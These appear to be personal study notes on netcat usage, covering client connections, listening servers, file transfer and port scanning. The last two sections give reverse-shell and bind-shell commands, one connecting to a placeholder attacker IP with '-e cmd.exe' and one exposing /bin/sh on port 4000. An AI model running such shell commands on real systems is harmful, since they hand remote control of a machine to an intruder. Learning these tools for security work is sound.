### Basics of Connections with netcat

* Traditional `nc` will work only over TCP and UDP.
* `ncat` supports SSL and IPv6
* netcat performs the tasks of both the client/server.

## Netcat usage

#### Creating a client with netcat

* `nc [options] host port`
  * This will create a connection to the host via the port specified.
  * `-n` - is an option to specify IP/numeric-only host. Bypasses DNS name resolution.
* Example:
  * `nc -v `example.com` 80`
* Once connected you may not see a prompt.
  * You can still send stuff by typing and hitting enter.
* For an example we can send a HTTP request to the server.
  * We can use curl to figure out what we need to send.
  * `curl -v -I example.com`
  * We see the HEAD HTTP request.
  * We can either type that into `ncat` or we can pipe it to it.
  * `printf "<request>" | nc `example.com` 80`

#### Creating a server with netcat

* `nc -lp 4000` - Starts netcat listening on port 4000
  * `-l` - listen
  * `-p` - port
  * Combined into one for simplicity
* It is possible to be the server and client on the same host.

#### Transferring files between two hosts

* `nc -vlp <port> > <file>`
  * This creates a server and saves the incoming data.
  * `nc -v <ip> <port> < <file>`
    * This pushes the file to the server.

#### Scanning ports with Netcat

* `-z` - Only tries to connect to the port and finds out which are open.
* `ncat` doesn't have this ability, `nc` does.
* `-w` - Waits the number of seconds provided before moving on.

#### Reverse Shell using netcat

* Attacking machine:
  * `nc -vlp 4000`
* Target machine:
  * `nc -v <attacker ip> <port> -e cmd.exe`
    * In this instance this is a windows machine.
* `-e` - executes a command after connection is established.

#### Bind Shell

* Target machine:
  * `nc -vlp 4000 -e /bin/sh`
* Attack machine:
  * \`nc -v \<ip\> \<port\>